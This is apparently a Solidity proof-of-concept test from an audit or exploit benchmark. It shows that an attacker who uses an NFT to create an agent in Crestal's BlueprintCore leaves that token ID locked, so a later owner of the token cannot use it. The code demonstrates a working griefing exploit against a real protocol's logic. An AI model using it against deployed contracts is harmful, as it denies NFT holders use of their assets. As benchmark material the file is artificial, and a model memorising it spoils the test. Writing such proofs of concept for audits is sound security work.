// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L07_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice;
    address bob;

    function _setupNft() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        alice = address(0xA11CE1);
        bob = address(0xB0B);
        nft.mint(alice, 123);
        nft.mint(bob, 456);
    }

    function _data(bytes32 pid, uint256 tokenId) private pure returns (bytes memory) {
        return abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (pid, "base64Proposal", address(0), "https://app.crestal.network", tokenId)
        );
    }

    function exploit() internal override {
        _setupNft();
        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 pidBefore = keccak256("proj-before");
        bytes32 pidAfter = keccak256("proj-after");
        bytes32 pidAlice = keccak256("proj-alice");

        // Before probe: Bob creates an agent with his fresh NFT 456 -> must succeed
        vm.prank(bob);
        bool okBefore = _probe("bobCreateAgentWithNFT", address(blueprint), _data(pidBefore, 456));
        assertTrue(okBefore, "before probe should succeed");

        // Attacker (Alice) uses NFT 123 to create an agent, marking nftTokenIdMap[123] = Pickup
        vm.prank(alice);
        blueprint.createAgentWithNFT(pidAlice, "base64Proposal", address(0), "https://app.crestal.network", 123);

        // NFT 123 transferred to Bob on the secondary market (same-block acquisition)
        nft.mint(bob, 123);

        // After probe: Bob attempts a fresh creation with the transferred NFT 123 -> must revert
        vm.prank(bob);
        bool okAfter = _probe("bobCreateAgentWithNFT", address(blueprint), _data(pidAfter, 123));
        assertFalse(okAfter, "after probe should revert: token id locked");
    }
}
